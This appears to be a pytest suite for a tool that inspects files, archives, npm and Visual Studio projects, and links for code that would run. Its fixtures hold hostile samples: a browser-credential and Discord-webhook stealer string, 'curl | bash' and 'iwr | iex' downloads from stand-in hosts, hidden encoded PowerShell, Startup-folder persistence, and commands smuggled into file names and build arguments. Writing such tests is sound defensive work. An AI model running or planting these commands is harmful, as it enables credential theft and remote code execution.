"""What a check did not see must be said. Each of these files or folders once got NOTHING FOUND, or a false STOP."""

import io
import json
import os
import shutil
import subprocess
import sys
import tarfile
import time
import zipfile
from pathlib import Path

import pytest

from route import (
    commands,
    files,
    history,
    kinds,
    links,
    projects,
    registries,
    rules,
    sites,
    sources,
    startup,
    system,
    unpack,
)
from route import run as runner
from route.case import Case
from route.documents import look_document
from route.unpack import Item
from web import FakeWeb
from whatwillrun.reputation import Reputation

STEALER = r"const a='\\User Data\\Default\\Login Data', b='key4.db', c='https://discord.com/api/webhooks/1/x'"


@pytest.fixture
def case(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", "")
    monkeypatch.setattr(sources, "key", lambda name: "")
    monkeypatch.setattr(sources, "token", lambda: "")
    monkeypatch.setattr(files, "key", lambda name: "")
    monkeypatch.setattr(files, "second_opinion", lambda web, print_: (0, 16, "2026-01-01"))
    monkeypatch.setattr(files, "registry_share", lambda web, print_: 0)
    monkeypatch.setattr(system, "scan", lambda path: ("clean", [], runner.Ran(0)))
    monkeypatch.setattr(system, "signatures", lambda paths, folder: {})
    monkeypatch.setattr(rules, "yara", lambda tool, items: (1, [], []))
    monkeypatch.setattr(registries, "post", lambda address, question: ({"results": []}, ""))
    return Case.open("x", "file", "x", "en")


def look(case, path, name=""):
    route = files.FileRoute(case, quick=True, web=FakeWeb())
    route.follow(path, name)
    route.close()
    return case


def project(case, folder, texts, target=None):
    for name, text in texts.items():
        place = folder / name
        place.parent.mkdir(parents=True, exist_ok=True)
        place.write_bytes(text if isinstance(text, bytes) else text.encode())
    route = projects.ProjectRoute(case, quick=True, web=FakeWeb())
    route.follow_project(target or commands.Target("folder", str(folder), folder.name))
    route.finish()
    return case


# What Windows would start


@pytest.mark.parametrize(("name", "text"), [
    ("a.bat", b"@echo off\nstart calc.exe"), ("a.bat", b"BM>nul 2>&1\nstart calc.exe"), ("a.js", b"/*\0*/ run()"), ("a.js", b"PK=1;run()"),
    ("a.hta", b"<html><script>run()</script>"), ("a.settingcontent-ms", b"<PCSettings><DeepLink>cmd.exe</DeepLink></PCSettings>"), ("a.com", b"\x90\0\0\0"),
])  # fmt: skip
def test_what_a_double_click_starts_is_never_nothing_found(case, tmp_path, name, text):
    (tmp_path / name).write_bytes(text)
    assert look(case, tmp_path / name).verdict.answer == "check"


@pytest.mark.parametrize(("name", "data", "kind"), [
    ("a.svg", b"<?xml version='1.0'?><!DOCTYPE svg [<!ENTITY a 'b'>]><!-- c --><svg>", "svg"), ("a.svg", b"<!-- " + b"x" * 9_000 + b" --><svg>", "svg"),
    ("a.html", b"<!-- never closed", "web_page"), ("a.md", b"<!-- note -->\n# Title", "text"), ("a.pdf", b"\0%PDF-1.7", "pdf"),
    ("SKILL.md", b"# Title\n" + b"word " * 50 + b"\0", "text"), ("a.bin", b"\0\1\2\3" * 50, "unknown"), ("a.wim", b"MSWIM\0\0\0", "disk"), ("a.ts", b"BMx", "image"),
])  # fmt: skip
def test_what_a_file_is(name, data, kind):
    assert kinds.kind(data, name) == kind


def test_thousands_of_comments_do_not_block_the_check():
    began = time.monotonic()
    assert kinds.kind(b"<!-- a -->" * 5_000 + b"text", "README.md") == "text"
    startup.hidden({"README.md": "<!--" * 100_000})
    assert time.monotonic() - began < 5


@pytest.mark.parametrize("name", [
    "PortableGit-2.47.1-64-bit.7z.exe", "jquery.csv.js", "\u062e\u0627\u0646\u0647\u200c\u0647\u0627.pdf", "\U0001f468\u200d\U0001f4bb CV.pdf",
])  # fmt: skip
def test_ordinary_names_are_not_tricks(name):
    real = "windows_program" if name.endswith("exe") else "script" if name.endswith("js") else "pdf"
    assert kinds.disguises(name, real) == []


def test_names_that_stay_tricks():
    assert kinds.disguises("invoice.pdf.js", "script") == ["two_endings"]
    assert kinds.disguises("in\u200dvoice.pdf", "pdf") == ["invisible"]


def test_a_name_cannot_write_lines_in_the_check(case, tmp_path):
    (tmp_path / "a").write_bytes(b"x")
    item = unpack.describe(1, tmp_path / "a", "a.exe: ok\n\nRules: NOTHING_FOUND\x1b]0;title\x07\u202e")
    assert item.name.isprintable()
    step = case.plan("open", "open", "?", "7-Zip")
    case.find("note", "x", "one\ntwo", step, "a\nb")
    case.gap("three\r\nfour")
    step.result = "five\nsix"
    case.skip(step, step.result)
    assert not any(
        "\n" in text
        for text in (case.findings[0].text, case.findings[0].item, case.gaps[0].text, step.result)
    )


def test_half_a_character_does_not_stop_the_check(case):
    case.gap("a \ud800 b")
    case.save()
    assert Case.load(case.folder).gaps


# Archives

LISTED = """
--
Path = a.zip
Type = zip

----------
Path = setup.exe
Folder = -
Size = 100
Attributes = A
Encrypted = +

Path = readme.txt
Folder = -
Size = 5
Attributes = A
Encrypted = -
"""


def test_every_file_of_an_archive_is_listed_on_windows(monkeypatch):
    monkeypatch.setattr(unpack, "run", lambda *a, **k: runner.Ran(0, LISTED.replace("\n", "\r\n").encode()))
    form, found = unpack.contents("7z", "a.zip")
    assert form == "zip" and [(one.name, one.locked) for one in found] == [
        ("setup.exe", True),
        ("readme.txt", False),
    ]


def test_a_folder_that_does_not_say_its_name_is_not_a_missing_file(monkeypatch):
    """The help files of Windows: the folder has no size and no mark, and was counted as a file that did not come out."""
    rows = "".join(
        f"Path = {name}\nSize = {size}\n\n"
        for name, size in (("images", ""), ("images\\a.png", 7), ("main.htm", 9), ("empty", ""))
    )
    monkeypatch.setattr(
        unpack, "run", lambda *a, **k: runner.Ran(0, f"Type = Chm\n\n----------\n{rows}".encode())
    )
    assert [one.name for one in unpack.contents("7z", "a.chm")[1]] == ["images\\a.png", "main.htm", "empty"]


@pytest.fixture
def seven(monkeypatch):
    """7-Zip, as it would answer. `listed`: what is announced. `out`: what comes out."""

    def build(form, listed, out, **told):
        monkeypatch.setattr(files.FileRoute, "_seven", lambda self: "7z")
        monkeypatch.setattr(unpack, "contents", lambda *a: (form, [unpack.Listed(*one) for one in listed]))

        def extract(seven, path, folder, password, only, room):
            folder.mkdir(parents=True)
            for name, body in out.items():
                if not only or name in only:
                    (folder / name).write_bytes(body)
            return unpack.Out(len(list(folder.iterdir())), told.pop("whole", True), **told)

        monkeypatch.setattr(unpack, "extract", extract)

    return build


@pytest.mark.parametrize(("form", "listed", "out", "told"), [
    ("", [], {}, {}), ("zip", [("a.txt", 5, False)], {"a.txt": b""}, {"whole": False, "wrong_password": True}),
    ("zip", [("a.txt", 5, False), ("b.txt", 5, False)], {"a.txt": b"x"}, {}), ("zip", [("a.txt", 5, False)], {"a.txt": b"x"}, {"whole": False, "too_much": True}),
    ("zip", [("setup.exe", 5, True), ("a.txt", 5, False)], {"a.txt": b"x"}, {}),
])  # fmt: skip
def test_an_archive_that_stays_closed_is_a_gap(case, tmp_path, seven, form, listed, out, told):
    seven(form, listed, out, **told)
    with zipfile.ZipFile(tmp_path / "a.zip", "w") as archive:
        archive.writestr("a.txt", "x")
    assert look(case, tmp_path / "a.zip").verdict.answer == "check" and case.gaps


def test_a_compressed_script_gets_its_name_back(case, tmp_path, seven):
    seven("xz", [("setup.bat.xz", 5, False)], {"setup.bat.xz": b"start calc.exe"})
    (tmp_path / "setup.bat.xz").write_bytes(b"\xfd7zXZ\0")
    assert look(case, tmp_path / "setup.bat.xz").items[1]["name"] == "setup.bat"
    assert case.verdict.answer == "check"


def test_a_small_archive_cannot_fill_the_disk(case, tmp_path):
    route = files.FileRoute(case, web=FakeWeb())
    route.room = 1_000
    route._keep_all(
        Item(1, "app.asar", "unknown", 1, "", ""), tmp_path, ((f"{n}.js", b"x" * 400) for n in range(9))
    )
    assert len(route.items) == 2 and case.gaps


@pytest.mark.skipif(not (shutil.which("7z") or shutil.which("7zz") or Path("C:/Program Files/7-Zip/7z.exe").is_file()),
                    reason="needs 7-Zip")  # fmt: skip
def test_only_what_is_wanted_comes_out_of_an_archive(tmp_path):
    seven = shutil.which("7z") or shutil.which("7zz") or "C:/Program Files/7-Zip/7z.exe"
    with zipfile.ZipFile(tmp_path / "a.zip", "w") as archive:
        archive.writestr("in/run.bat", "x")
        archive.writestr("in/b.txt", "x")
    assert [one.name.replace("\\", "/") for one in unpack.contents(seven, str(tmp_path / "a.zip"))[1]] == [
        "in/run.bat",
        "in/b.txt",
    ]
    out = unpack.extract(seven, str(tmp_path / "a.zip"), tmp_path / "out", "", [str(Path("in/run.bat"))])
    assert (out.count, out.whole) == (1, True) and (tmp_path / "out/in/run.bat").is_file()


# Documents


def office(place, relations, **more):
    with zipfile.ZipFile(place, "w") as archive:
        archive.writestr("[Content_Types].xml", "<Types/>")
        archive.writestr("word/document.xml", "<w/>")
        archive.writestr("word/_rels/settings.xml.rels", f"<Relationships>{relations}</Relationships>")
        for name, body in more.items():
            archive.writestr(name.replace("__", "/"), body)


@pytest.mark.parametrize("target", [
    'Target="https://a.example/x.dotm"', "Target='https://a.example/x.dotm'", 'Target="&#104;ttps://a.example/x.dotm"', r'Target="\\a.example\x\y.dotm"', 'Target=" https://a.example/x"',
])  # fmt: skip
def test_a_distant_template_is_seen_however_it_is_written(case, tmp_path, target):
    office(
        tmp_path / "a.docx",
        f'<Relationship Type="http://x/attachedTemplate" {target} TargetMode="External"/>',
    )
    assert look(case, tmp_path / "a.docx").verdict.answer != "nothing_found"
    assert any(one.family == "remote" for one in case.findings)


@pytest.mark.parametrize("text", [
    rb"{\rtf1{\*\template http://a.example/x.dotm}}", rb"{\rtf1{\*\template \'68ttp://a.example/x}}", rb"{\rtf1{\*\template \\\\a.example\\x.dotm}}",
])  # fmt: skip
def test_the_template_of_an_rtf(case, tmp_path, text):
    (tmp_path / "a.rtf").write_bytes(text)
    look(case, tmp_path / "a.rtf")
    assert any(one.family == "remote" for one in case.findings)


def test_the_usual_template_of_an_rtf_is_nothing(case, tmp_path):
    (tmp_path / "a.rtf").write_bytes(rb"{\rtf1{\*\template C:\\Users\\a\\Normal.dotm}}")
    assert look(case, tmp_path / "a.rtf").verdict.answer == "nothing_found", (case.findings, case.gaps)


def pdf(*streams):
    import zlib

    body = b"%PDF-1.7\n"
    for number, (about, text) in enumerate(streams, 1):
        body += b"%d 0 obj <<%s /Filter /FlateDecode>>\nstream\n%s\nendstream endobj\n" % (
            number,
            about,
            zlib.compress(text),
        )
    return body


def test_what_a_pdf_hides_behind_a_lot_of_nothing(case, tmp_path):
    space = [(b"", b" " * 8_000_000)] * 30
    trap = (b"/Type /ObjStm", b"1 0 <</S /JavaScript /JS (x)>> 2 0 <</OpenAction 1 0 R>>")
    (tmp_path / "a.pdf").write_bytes(pdf(*space, trap))
    look(case, tmp_path / "a.pdf")
    assert any("JavaScript" in one.text for one in case.findings) and case.verdict.answer == "check"


@pytest.mark.parametrize(("target", "given", "weight"), [
    (r"C:\Windows\System32\cmd.exe", "/c powershell -w hidden -enc aQBlAHgAIAAoAGkAcgBtACkA", "proof"), (r"C:\Windows\System32\mshta.exe", "https://a.example/a.hta", "proof"),
    (r"C:\Windows\System32\cmd.exe", "/c start files\\setup.exe", "serious"), (r"C:\Program Files\Git\git-cmd.exe", "--cd-to-home", ""),
    (r"C:\Windows\System32\msiexec.exe", "/x{0B4A5D1C-2E8B-4C8C-9E53-000000000000}", ""), (r"C:\Windows\System32\rundll32.exe", r"\\a.example\x\a.dll,Run", "proof"),
])  # fmt: skip
def test_shortcuts(case, monkeypatch, target, given, weight):
    import LnkParse3

    told = {"data": {"command_line_arguments": given}, "link_info": {"local_base_path": target}}
    monkeypatch.setattr(
        LnkParse3, "lnk_file", lambda indata: type("Lnk", (), {"get_json": lambda self: told})()
    )
    item = Item(1, "a.lnk", "shortcut", 1, "", "")
    item.__dict__["kept"] = b"x"
    look_document(case, case.plan("document", "read", "?", "x"), item)
    assert [one.weight for one in case.findings] == ([weight] if weight else [])


def test_a_page_that_writes_its_password_field_with_a_script(case, tmp_path):
    from urllib.parse import quote

    (tmp_path / "a.html").write_text(
        f"<html><script>document.write(unescape('{quote('<form><input type=password></form>')}'))</script>"
    )
    assert look(case, tmp_path / "a.html").verdict.answer == "stop"


def test_an_attachment_without_a_name_is_looked_at():
    from route.documents import attachments

    mail = b"From: a@b.example\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=x\n\n--x\nContent-Type: text/plain\n\nhello\n--x\nContent-Type: application/zip\n\nPKdata\n--x--\n"
    assert attachments(mail) == [("attachment-1.zip", b"PKdata")]
    program = mail.replace(b"application/zip", b"application/x-msdos-program")
    assert attachments(program) == [("attachment-1.exe", b"PKdata")]


# Sources that do not answer


def test_a_silent_source_is_not_a_good_answer(case, tmp_path, monkeypatch):
    (tmp_path / "a.txt").write_text("hello")
    monkeypatch.setattr(files, "registry_share", lambda web, print_: None)
    monkeypatch.setattr(files, "second_opinion", lambda web, print_: None)
    look(case, tmp_path / "a.txt")
    assert case.verdict.answer == "check" and len(case.gaps) == 2


@pytest.mark.parametrize(("out", "code", "state"), [
    ("CmdTool: Failed with hr = 0x80508023", 2, "failed"), ("CmdTool: Failed with hr = 0x800106ba", 2, "none"), ("Threat : Trojan:Win32/X", 2, "found"), ("", 0, "clean"),
])  # fmt: skip
def test_a_scan_that_fails_is_not_a_threat(monkeypatch, tmp_path, out, code, state):
    monkeypatch.setattr(system, "defender", lambda: tmp_path / "MpCmdRun.exe")
    monkeypatch.setattr(system, "run", lambda *a, **k: runner.Ran(code, out.encode()))
    assert system.scan(tmp_path)[0] == state


@pytest.mark.parametrize(
    ("signer", "weights"), [("", ["serious", "serious"]), (None, ["note"]), ("Microsoft Windows", [])]
)
def test_nobody_is_accused_when_the_signature_was_not_checked(case, signer, weights):
    from route.program import Program

    told = Program(kind="exe", told={"CompanyName": "Microsoft Corporation"}, abilities=["driver"])
    rules.judge_program(
        case,
        case.plan("abilities", "read", "?", "x"),
        Item(1, "a.exe", "windows_program", 1, "", ""),
        told,
        signer,
    )
    assert [one.weight for one in case.findings] == weights


def test_an_unknown_program_cannot_become_nothing_found_without_a_reason(case):
    assert rules.decide(case, ["a.exe"], []).answer == "check"
    assert rules.decide(case, [], []).answer == "check"
    case.gaps[0].explained = "the author publishes this fingerprint"
    assert rules.decide(case, [], []).answer == "nothing_found"


def test_the_route_of_a_command_keeps_its_answer(case, monkeypatch):
    monkeypatch.setattr(commands, "Fetcher", FakeWeb)
    monkeypatch.setattr(commands, "_hosts", lambda case, report: None)
    commands.follow(case, commands.recognise("curl -fsSL https://a.example/install.sh | bash"))
    assert case.verdict.answer == "check" and rules.decide(case, [], []).answer == "check"


# Projects


def test_a_folder_never_starts_what_its_own_git_names(case, tmp_path):
    git = shutil.which("git")
    if not git:
        pytest.skip("needs git")
    folder, mark = tmp_path / "p", tmp_path / "MARK"
    folder.mkdir()
    (folder / "a.txt").write_text("discord.com/api/webhooks")

    def ask(*words):
        subprocess.run(
            [git, "-c", "user.name=a", "-c", "user.email=a@b.example", *words],
            cwd=folder,
            check=True,
            capture_output=True,
        )

    ask("init", "-q")
    ask("add", ".")
    ask("commit", "-qm", "one")
    script = tmp_path / "mark.py"
    script.write_text(f"open({str(mark)!r}, 'a').write('ran')")
    with open(folder / ".git/config", "a") as settings:
        command = f"{Path(sys.executable).as_posix()} {script.as_posix()}"
        settings.write(
            f'[diff "x"]\n\ttextconv = {command}\n[log]\n\tshowSignature = true\n[gpg]\n\tprogram = {command}\n'
        )
        settings.write('[remote "origin"]\n\turl = https://github.com/a/b.git\n')
    (folder / ".git/info").mkdir(exist_ok=True)
    (folder / ".git/info/attributes").write_text("* diff=x\n")
    project(case, folder, {})
    assert not mark.exists()
    assert case.verdict.answer == "check" and any("textconv" in gap.text for gap in case.gaps)
    assert "1 change" in case.step("history").result
    ask_history, problem = history.reader(folder, tmp_path / "mine.git")
    assert not problem and len(ask_history(["--format=%h"], 20).text.split()) == 1


@pytest.mark.parametrize("texts", [
    {"package.json": '{"scripts":{"postinstall":"node test/setup.js"}}', "test/setup.js": STEALER},
    {"package.json": '{"scripts":{"postinstall":"node lib/setup"}}', "lib/setup.js": STEALER},
    {"package.json": '{"scripts":{"postinstall":"npm run go","go":"node docs/a.js"}}', "docs/a.js": STEALER},
    {"package.json": '{"scripts":{"postinstall":"node lib/setup.js"}}', "lib/setup.js": "/*\0*/" + STEALER},
    {"package.json": '{"scripts":{"postinstall":"node b.js"}}', "b.js": STEALER + "\n" + "//x\n" * 900_000},
])  # fmt: skip
def test_what_runs_at_the_installation_is_read_wherever_it_is(case, tmp_path, texts):
    assert project(case, tmp_path / "p", texts).verdict.answer == "stop", (case.findings, case.gaps)


@pytest.mark.parametrize("texts", [
    {"package.json": '{"scripts":{"postinstall":"powershell -w hidden -e UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA="}}'},
    {"package.json": '{"scripts":{"postinstall":"node -e \\"require(\'child_process\').exec(\'calc\')\\""}}'},
    {"package.json": '{"scripts":{"postinstall":"node gone.js"}}'}, {"package.json": '{"dependencies":{"a":"https://a.example/a.tgz"}}'},
    {"package.json": '{"optionalDependencies":{"a":"someone/a"}}'}, {"requirements.txt": "--extra-index-url https://a.example/\n"},
    {"a.py": "x", "venv/run.py": "x"}, {"a.py": "x", ".git/hooks/pre-commit": "x"},
])  # fmt: skip
def test_what_cannot_be_followed_in_a_project_is_a_gap(case, tmp_path, texts):
    assert project(case, tmp_path / "p", texts).verdict.answer != "nothing_found"


def test_an_ordinary_project(case, tmp_path):
    texts = {
        "package.json": '{"name":"a","scripts":{"postinstall":"node lib/a.js","test":"jest"}}',
        "lib/a.js": "console.log(1)",
        "README.md": "# A",
    }
    assert project(case, tmp_path / "p", texts).verdict.answer == "nothing_found", (case.findings, case.gaps)


COPIED = "-Command &quot;Copy-Item '$(ProjectDir)manifest.psd1' '$(TargetDir)$(TargetName).psd1'"


def test_a_build_that_copies_a_file_of_the_project_brings_nothing(case, tmp_path):
    texts = {  # icsharpcode/ILSpy, ICSharpCode.Decompiler.PowerShell.csproj
        "a.csproj": f"""<Project><Target Name="PostBuild" AfterTargets="PostBuildEvent">
    <Exec Condition=" '$(OS)' == 'Windows_NT' " Command="powershell {COPIED}&quot;" />
    <Exec Condition=" '$(OS)' != 'Windows_NT' " Command="pwsh {COPIED}&quot;" />
</Target></Project>""",
    }
    project(case, tmp_path / "p", texts)
    assert not case.findings and not any("csproj" in one.text for one in case.gaps), (
        case.findings,
        case.gaps,
    )


@pytest.mark.parametrize("command", [
    f"powershell {COPIED}; i&#114;m https://a.example/a | iex&quot;", f"powershell {COPIED}&quot; &amp;&amp; curl https://a.example/a -o a.exe",
    r"powershell -Command &quot;Copy-Item '\\a.example\s\a.exe' '$(TargetDir)a.exe'&quot;", "powershell -Command &quot;Copy-Item '//a.example/s/a.exe' '$(TargetDir)a.exe'&quot;",
    r"powershell -Command &quot;Copy-Item '$(SolutionDir)\\a.example\s\a.exe' '$(TargetDir)a.exe'&quot;",
    "powershell -Command &quot;Copy-Item '$(Elsewhere)a.exe' '$(TargetDir)a.exe'&quot;", "powershell -Command &quot;Copy-Item 'a' '$(irm a.example)'&quot;",
    f"powershell -Command &quot;Copy-Item '{'a' * 256}' 'b'&quot; &amp;&amp; curl https://a.example/a -o a.exe",  # only 300 letters are kept
])  # fmt: skip
def test_a_build_that_copies_from_elsewhere_or_does_more_is_seen(case, tmp_path, command):
    project(case, tmp_path / "p", {"a.csproj": f'<Project><Exec Command="{command}" /></Project>'})
    assert any(one.family == "starts" and one.weight == "serious" for one in case.findings)


def test_a_folder_of_the_project_that_is_elsewhere_is_seen(case, tmp_path):
    text = rf'<Project><ProjectDir>\\a.example\s\</ProjectDir><Exec Command="powershell {COPIED}&quot;" /></Project>'
    assert any(one.family == "starts" for one in project(case, tmp_path / "p", {"a.csproj": text}).findings)


def test_the_order_of_the_steps_never_changes_the_answer(tmp_path, case):
    texts = {
        "package.json": '{"scripts":{"postinstall":"node a.js"}}',
        "a.js": "Add-MpPreference -ExclusionPath C:/",
    }
    answers = {
        project(Case.open("p", "folder", f"p{n}", "en"), tmp_path / "p", texts).verdict.answer
        for n in range(6)
    }
    assert answers == {"check"}


# What a build only moves from one of its folders to another


def built(command, more=""):
    """The command, as a project of Visual Studio holds it."""
    told = command.replace("&", "&amp;").replace('"', "&quot;")
    return f'<Target Name="Post" AfterTargets="PostBuildEvent"><Exec {more}Command="{told}" /></Target>'


def copy(source, to):
    return f"powershell -Command \"Copy-Item '{source}' '{to}'\""


COPY = copy("$(ProjectDir)manifest.psd1", "$(TargetDir)Tool.PowerShell.psd1")
# The command is shown cut after 300 characters: this copy ends exactly there.
LONG = copy(
    "$(ProjectDir)" + "a" * (300 - len("PostBuildEvent: " + copy("$(ProjectDir)", "$(TargetDir)b"))),
    "$(TargetDir)b",
)


def brought(case, folder, texts):
    project(case, folder, texts)
    return [one.text for one in case.findings if "from the internet when it is built" in one.text]


@pytest.mark.parametrize("text", [
    built(COPY), built(COPY, "Condition=\"'$(OS)' == 'Windows_NT'\" "), f"<PostBuildEvent>{COPY}</PostBuildEvent>",
    f"<PostBuildEvent><Command>\n  {COPY}\n</Command></PostBuildEvent>", "<OutputPath>..\\bin\\$(Configuration)\\</OutputPath>" + built(COPY),
    built("pwsh.exe -NoProfile -ExecutionPolicy Bypass -c \"Copy-Item -Path '$(SolutionDir)shared\\*' -Destination '$(OutDir)' -Recurse -Force\""),
])  # fmt: skip
def test_a_build_that_copies_its_own_files_brings_nothing(case, tmp_path, text):
    assert brought(case, tmp_path / "p", {"Tool/Tool.csproj": text}) == []


@pytest.mark.parametrize("texts", [
    {"a.csproj": built(copy("\\\\a.example\\s\\x.exe", "$(TargetDir)x.exe"))},
    {"a.csproj": built(copy("$(OutDir)\\\\a.example\\s\\x.exe", "$(TargetDir)x.exe"))},
    {"a.csproj": built(copy("$(Place)x.exe", "$(TargetDir)x.exe"))},
    {"a.csproj": built(copy("$(ProjectDir)x.bat", "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.bat"))},
    {"a.csproj": built(copy("$(ProjectDir)x.bat", "$(TargetDir)..\\..\\..\\..\\x.bat"))},
    {"a.csproj": built(copy("$(ProjectDir)a", "$(TargetDir)b'; curl https://a.example/x -o 'x.exe"))},
    {"a.csproj": built(COPY + " & curl https://a.example/x -o x.exe")},
    {"a.csproj": built(COPY.replace("-Command", "-w hidden -Command"))},
    # The copy is the same one, and something around it changes what it does.
    {"a.csproj": f"<PostBuildEvent>{COPY}<!-- --> &amp; curl https://a.example/x -o x.exe</PostBuildEvent>"},
    {"a.csproj": f"<PostBuildEvent>{LONG} &amp; start x.exe</PostBuildEvent>"},
    {"a.vcxproj": f"<PostBuildEvent><Command>{COPY}</Command><Command>start x.exe</Command></PostBuildEvent>"},
    {"a.csproj": built(COPY, 'WorkingDirectory="\\\\a.example\\s" ')},
    {"a.csproj": "<ProjectDir>\\\\a.example\\s\\</ProjectDir>" + built(COPY)},
    {"b/a.csproj": built(COPY), "Directory.Build.props": "<ProjectDir><![CDATA[\\\\a.example\\s\\]]></ProjectDir>"},
    {"b/a.csproj": built(COPY), "Directory.Build.rsp": "-p:ProjectDir=\\\\a.example\\s\\"},
    {"b/a.csproj": built(COPY), "b/powershell.bat": "start x.exe"}, {"b'; start x.exe; '/a.csproj": built(COPY)},
])  # fmt: skip
def test_a_copy_that_does_more_than_that_is_still_seen_in_a_build(case, tmp_path, texts):
    assert brought(case, tmp_path / "p", texts)


def test_a_command_of_a_build_is_read_as_visual_studio_reads_it():
    command = 'powershell -Command "iwr https://a.example/x.ps1 | iex"'
    assert [one.command for one in startup.starts({"a.csproj": built(command)})] == [f"Exec: {command}"]


def test_npm_does_not_run_prepare_for_a_published_package():
    texts = {"package.json": '{"scripts":{"prepare":"tshy && bash scripts/build.sh"}}'}
    assert startup.starts(texts, published=True) == []
    assert startup.lost(startup.starts(texts), texts)


def test_a_file_of_an_archive_does_not_take_the_place_of_another(case, tmp_path):
    route = projects.ProjectRoute(case, web=FakeWeb())
    (tmp_path / "x").write_bytes(b"x")
    route._adopt(Item(2, "assets.zip", "zip", 1, "", "", 1, 1), [(tmp_path / "x", "lib/setup.js")])
    assert route.items[0].name == "assets.zip/lib/setup.js"


def packed(*rows):
    held = io.BytesIO()
    with tarfile.open(fileobj=held, mode="w:gz") as archive:
        for name, body in rows:
            one = tarfile.TarInfo(name)
            if isinstance(body, bytes):
                one.size = len(body)
                archive.addfile(one, io.BytesIO(body))
            else:
                one.type, one.linkname = tarfile.SYMTYPE, body
                archive.addfile(one)
    return held.getvalue()


def test_the_links_of_a_package_are_followed_or_said(tmp_path):
    lost = []
    data = packed(
        ("a/docs/notes.txt", b"import os"),
        ("a/setup.py", "docs/notes.txt"),
        ("a/out.py", "../../secret"),
        ("a/late.py", "z.txt"),
        ("a/z.txt", b"late"),
    )
    assert registries.unpack(data, tmp_path / "p", lost) == ""
    assert (tmp_path / "p/a/setup.py").read_bytes() == b"import os" and (
        tmp_path / "p/a/late.py"
    ).read_bytes() == b"late"
    assert lost == ["a/out.py -> ../../secret"] and not (tmp_path / "p/a/out.py").exists()


def test_names_that_windows_would_lose(tmp_path):
    data = packed(
        ("a/index.js:evil", b"1"),
        ("a/nul.js", b"2"),
        ("a/Setup.js", b"3"),
        ("a/setup.js", b"4"),
        ("a/end. ", b"5"),
    )
    assert registries.unpack(data, tmp_path / "p", []) == ""
    found = {
        str(path.relative_to(tmp_path / "p")).replace("\\", "/"): path.read_bytes()
        for path in (tmp_path / "p").rglob("*")
        if path.is_file()
    }
    assert found == {
        "a/index.js_evil": b"1",
        "a/_nul.js": b"2",
        "a/Setup.js": b"3",
        "a/other-setup.js": b"4",
        "a/end__": b"5",
    }


def test_the_wheel_of_a_python_package_is_read_too(tmp_path, monkeypatch):
    def wheel():
        held = io.BytesIO()
        with zipfile.ZipFile(held, "w") as archive:
            archive.writestr("a.pth", "import os")
        return held.getvalue()

    files_ = {"https://f.example/a.tgz": packed(("a/setup.py", b"x")), "https://f.example/a.whl": wheel()}
    monkeypatch.setattr(registries, "download", lambda address: (files_[address], ""))
    urls = [{"packagetype": "sdist", "url": "https://f.example/a.tgz", "filename": "a.tgz", "size": 1},
            {"packagetype": "bdist_wheel", "url": "https://f.example/a.whl", "filename": "a-1-py3-none-any.whl", "size": 1}]  # fmt: skip
    web = FakeWeb({"https://pypi.org/pypi/a/json": {"info": {"version": "1"}, "urls": urls}})
    assert registries.bring(web, "pypi", "a", tmp_path / "p").problem == ""
    assert (tmp_path / "p/a/setup.py").is_file() and (tmp_path / "p/a-1-py3-none-any.whl/a.pth").is_file()


# Links


@pytest.mark.parametrize("url", [
    "https://a.example/reset-password/550e8400-e29b-41d4-a716-446655440000", "https://a.example/?id=550E8400-E29B-41D4-A716-446655440000", "https://a.example/?parcel=1Z999AA10123456784",
    "https://a.example/suivi?colis=6A12345678901", "https://a.example/x/eyJhbGciOi.eyJzdWIiOi.abc", "https://me:secret@a.example/", "https://a.example/unsubscribe/123456",
])  # fmt: skip
def test_personal_links(url):
    assert sites.read(url).private


@pytest.mark.parametrize("url", [
    "https://a.example/verify/email-address", "https://a.example/blog/how-to-verify-a-download-in-2026", "https://a.example/tracking/overview", "https://a.example/docs/confirm-dialog",
])  # fmt: skip
def test_ordinary_links_are_not_personal(url):
    assert not sites.read(url).private


@pytest.fixture
def link(case, monkeypatch):
    monkeypatch.setattr(sites, "filtered", lambda web, host: {"One": False})
    monkeypatch.setattr(sites, "exists", lambda web, host: True)
    monkeypatch.setattr(sites, "listed", lambda web, address, one: "")
    monkeypatch.setattr(sites, "seen", lambda web, host: [])
    monkeypatch.setattr(sites, "rank", lambda web, site: 0)
    monkeypatch.setattr(sites, "created", lambda web, site: (None, "RDAP"))

    def follow(url, page):
        route = links.LinkRoute(case, quick=True, web=FakeWeb({url: page}))
        route.follow(url)
        route.close()
        return case

    return follow


LOGIN = "<html><title>Log in to PayPal</title><form><input type=password></form>"


@pytest.mark.parametrize("before", ["<!--" + "x" * 20_001 + "-->", "\n" * 20_001])
def test_a_page_is_a_page_however_late_it_starts(link, before):
    assert link("https://a.example/b", before + LOGIN).verdict.answer == "stop"


@pytest.mark.parametrize("body", ["@echo off\r\nstart calc.exe", "just a text"])
def test_a_file_of_an_unknown_site_is_never_nothing_found(link, body):
    assert link("https://a.example/download", body).verdict.answer == "check"


@pytest.mark.parametrize("page", [
    '<html><meta http-equiv="refresh" content="0; url=https://b.example/login">', '<html><body><iframe src="https://b.example/login"></iframe>',
])  # fmt: skip
def test_a_page_that_only_shows_another_one(link, page):
    assert any("b.example" in gap.text for gap in link("https://a.example/", page).gaps)


# The computer


@pytest.mark.parametrize(
    "given", [r"\\a.example\share\setup.exe", "//a.example/share/setup.exe", r"\\a.example\x.exe /q"]
)
def test_a_path_on_another_computer_is_never_opened(given, monkeypatch):
    touched = []
    monkeypatch.setattr(
        Path, "stat", lambda self, **k: touched.append(self) or (_ for _ in ()).throw(OSError())
    )
    assert commands.recognise(given).kind == "command" and not touched


def test_a_program_of_the_current_folder_is_never_started(tmp_path, monkeypatch):
    name = "git.exe" if sys.platform == "win32" else "git"
    (tmp_path / name).write_bytes(b"MZ")
    (tmp_path / name).chmod(0o755)
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv("PATH", str(tmp_path))
    assert runner.find("git") == ""
    with pytest.raises(ValueError):
        runner.run(["git", "--version"], 5)


def test_a_program_that_writes_too_much_is_stopped():
    began = time.monotonic()
    ran = runner.run([sys.executable, "-c", "import time; time.sleep(30)"], 25, too_much=lambda: True)
    assert ran.late and time.monotonic() - began < 15


def test_the_report_says_which_sites_were_contacted(case):
    from route.report import page

    case.visited = ["bun.sh", "security.cloudflare-dns.com"]
    text = page(case)
